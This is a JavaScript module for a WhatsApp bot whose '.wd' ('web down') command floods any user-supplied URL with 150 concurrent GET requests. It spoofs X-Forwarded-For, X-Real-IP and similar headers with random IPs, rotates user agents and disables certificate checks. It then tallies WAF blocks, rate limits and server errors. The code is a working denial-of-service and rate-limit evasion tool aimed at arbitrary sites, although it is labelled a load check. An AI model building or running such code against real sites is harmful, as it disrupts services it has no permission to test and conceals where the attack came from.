const http = require('http');
const https = require('https');
const { URL } = require('url');

const USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15',
    'Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0'
];

function randomOctet() {
    return Math.floor(Math.random() * 223) + 1;
}

function generateRandomProxyIp() {
    return `${randomOctet()}.${randomOctet()}.${randomOctet()}.${randomOctet()}`;
}

function extractRawTextFromMsg(msg) {
    const m = msg?.message || {};
    return String(
        m.conversation ||
        m.extendedTextMessage?.text ||
        m.imageMessage?.caption ||
        m.videoMessage?.caption ||
        m.buttonsResponseMessage?.selectedButtonId ||
        m.templateButtonReplyMessage?.selectedId ||
        m.listResponseMessage?.singleSelectReply?.selectedRowId ||
        m.ephemeralMessage?.message?.conversation ||
        m.ephemeralMessage?.message?.extendedTextMessage?.text ||
        ''
    ).trim();
}

function resolveTargetInput(args, extra, msg) {
    if (Array.isArray(args) && args.length > 0) {
        const joined = args.join(' ').trim();
        if (joined) return joined;
    }

    if (typeof args === 'string' && args.trim()) {
        const cleaned = args.trim().replace(/^\.?wd\b\s*/i, '').trim();
        if (cleaned) return cleaned;
    }

    if (typeof extra === 'string' && extra.trim()) {
        const cleaned = extra.trim().replace(/^\.?wd\b\s*/i, '').trim();
        if (cleaned) return cleaned;
    }

    const msgText = extractRawTextFromMsg(msg);
    if (msgText) {
        const match = msgText.match(/^\.?wd(?:\s+([\s\S]+))?$/i);
        if (match && match[1]) {
            return match[1].trim();
        }
    }

    return '';
}

function parseTargetUrl(rawInput) {
    const clean = String(rawInput || '')
        .trim()
        .replace(/^<|>$/g, '');
    if (!clean) return null;

    const urlMatch = clean.match(/(https?:\/\/[^\s]+|(?:[a-z0-9-]+\.)+[a-z]{2,}(?:\/[^\s]*)?)/i);
    const candidate = urlMatch ? urlMatch[1] : clean;
    if (!candidate || /\s/.test(candidate)) return null;

    const withScheme = /^https?:\/\//i.test(candidate) ? candidate : `https://${candidate}`;
    try {
        const parsed = new URL(withScheme);
        if (!['http:', 'https:'].includes(parsed.protocol)) return null;
        if (!parsed.hostname || !parsed.hostname.includes('.')) return null;
        return parsed;
    } catch (_) {
        return null;
    }
}

function sendProxyRequest(parsedUrl, timeoutMs = 4500) {
    return new Promise((resolve) => {
        const isHttps = parsedUrl.protocol === 'https:';
        const transport = isHttps ? https : http;
        const proxyIp = generateRandomProxyIp();
        const ua = USER_AGENTS[Math.floor(Math.random() * USER_AGENTS.length)];

        const options = {
            protocol: parsedUrl.protocol,
            hostname: parsedUrl.hostname,
            port: parsedUrl.port || (isHttps ? 443 : 80),
            path: `${parsedUrl.pathname || '/'}${parsedUrl.search || ''}`,
            method: 'GET',
            timeout: timeoutMs,
            rejectUnauthorized: false,
            headers: {
                'User-Agent': ua,
                'X-Forwarded-For': proxyIp,
                'X-Real-IP': proxyIp,
                'X-Client-IP': proxyIp,
                'True-Client-IP': proxyIp,
                'Via': `1.1 ${proxyIp}`,
                'Forwarded': `for=${proxyIp};proto=${parsedUrl.protocol.replace(':', '')}`,
                'Cache-Control': 'no-cache',
                'Pragma': 'no-cache',
                'Connection': 'close'
            }
        };

        const req = transport.request(options, (res) => {
            res.resume();
            resolve({
                status: res.statusCode || 0,
                proxyIp
            });
        });

        req.on('timeout', () => {
            req.destroy();
            resolve({ status: 'TIMEOUT', proxyIp });
        });

        req.on('error', () => {
            resolve({ status: 'ERR', proxyIp });
        });

        req.end();
    });
}

async function runRandomProxyWave(parsedUrl, totalRequests = 150, concurrency = 30) {
    const report = {
        sent: 0,
        ok2xx3xx: 0,
        wafOrRate4xx: 0,
        server5xx: 0,
        timeoutOrErr: 0,
        sampleProxies: []
    };

    let idx = 0;

    async function worker() {
        while (idx < totalRequests) {
            idx += 1;
            const res = await sendProxyRequest(parsedUrl, 4500);
            report.sent += 1;

            if (report.sampleProxies.length < 5 && !report.sampleProxies.includes(res.proxyIp)) {
                report.sampleProxies.push(res.proxyIp);
            }

            if (typeof res.status === 'number') {
                if (res.status >= 200 && res.status < 400) {
                    report.ok2xx3xx += 1;
                } else if (res.status === 403 || res.status === 429) {
                    report.wafOrRate4xx += 1;
                } else if (res.status >= 500) {
                    report.server5xx += 1;
                } else {
                    report.timeoutOrErr += 1;
                }
            } else {
                report.timeoutOrErr += 1;
            }
        }
    }

    const pool = Array.from({ length: Math.min(concurrency, totalRequests) }, () => worker());
    await Promise.all(pool);
    return report;
}

async function runWdCommand(sock, msg, args = [], extra = '') {
    const chatId = msg?.key?.remoteJid;
    if (!sock || !chatId) return;

    const rawTarget = resolveTargetInput(args, extra, msg);
    const parsedUrl = parseTargetUrl(rawTarget);

    if (!parsedUrl) {
        await sock.sendMessage(
            chatId,
            {
                text: [
                    `┌── ꜰᴀʜᴅɪɪ x ᴍᴅ • ᴡᴇʙ ᴅᴏᴡɴ (.ᴡᴅ)`,
                    `│ ❌ ᴜꜱᴀɢᴇ: .wd <link>`,
                    `│ 📌 ᴇxᴀᴍᴘʟᴇ: .wd https://example.com`,
                    `└ ꜱᴛᴀᴛᴜꜱ: ᴘʟᴇᴀꜱᴇ ᴘʀᴏᴠɪᴅᴇ ᴀ ᴠᴀʟɪᴅ ᴡᴇʙ ʟɪɴᴋ`
                ].join('\n')
            },
            { quoted: msg }
        );
        return;
    }

    await sock.sendMessage(
        chatId,
        {
            text: [
                `┌── ꜰᴀʜᴅɪɪ x ᴍᴅ • ʀᴀɴᴅᴏᴍ ᴘʀᴏxʏ ᴡᴀᴠᴇ`,
                `│ 🌐 ᴛᴀʀɢᴇᴛ: ${parsedUrl.href}`,
                `│ 🔀 ᴘʀᴏxɪᴇꜱ: ʀᴀɴᴅᴏᴍ ɪᴘꜱ + ᴜꜱᴇʀ-ᴀɢᴇɴᴛꜱ`,
                `│ 📦 ʀᴇQᴜᴇꜱᴛꜱ: 150 (30 ᴄᴏɴᴄᴜʀʀᴇɴᴛ)`,
                `└ ꜱᴛᴀᴛᴜꜱ: ʀᴜɴɴɪɴɢ ᴡᴇʙ ᴅᴏᴡɴ / ʟᴏᴀᴅ ᴄʜᴇᴄᴋ...`
            ].join('\n')
        },
        { quoted: msg }
    );

    const startedAt = Date.now();
    const stats = await runRandomProxyWave(parsedUrl, 150, 30);
    const elapsedSec = ((Date.now() - startedAt) / 1000).toFixed(2);

    await sock.sendMessage(
        chatId,
        {
            text: [
                `┌── ꜰᴀʜᴅɪɪ x ᴍᴅ • ᴡᴅ ʀᴇꜱᴜʟᴛ`,
                `│ 🎯 ᴛᴀʀɢᴇᴛ: ${parsedUrl.hostname}`,
                `│ 📊 ꜱᴇɴᴛ: ${stats.sent} | ⏱️ ᴛɪᴍᴇ: ${elapsedSec}ꜱ`,
                `│ ✅ 2xx/3xx: ${stats.ok2xx3xx} | 🛡️ 403/429: ${stats.wafOrRate4xx}`,
                `│ 💥 5xx: ${stats.server5xx} | ⏳ ᴛɪᴍᴇᴏᴜᴛ/ᴇʀʀ: ${stats.timeoutOrErr}`,
                `│ 🌍 ᴘʀᴏxʏ ɪᴘꜱ: ${stats.sampleProxies.join(', ')}`,
                `└ ꜱᴛᴀᴛᴜꜱ: ᴄᴏᴍᴘʟᴇᴛᴇᴅ`
            ].join('\n')
        },
        { quoted: msg }
    );
}

module.exports = {
    name: 'wd',
    command: ['wd', 'webdown'],
    aliases: ['webdown', 'wdlink'],
    category: 'tools',
    description: 'Run web down / random proxy load check on a target URL',
    execute: runWdCommand,
    run: runWdCommand,
    handler: runWdCommand
};
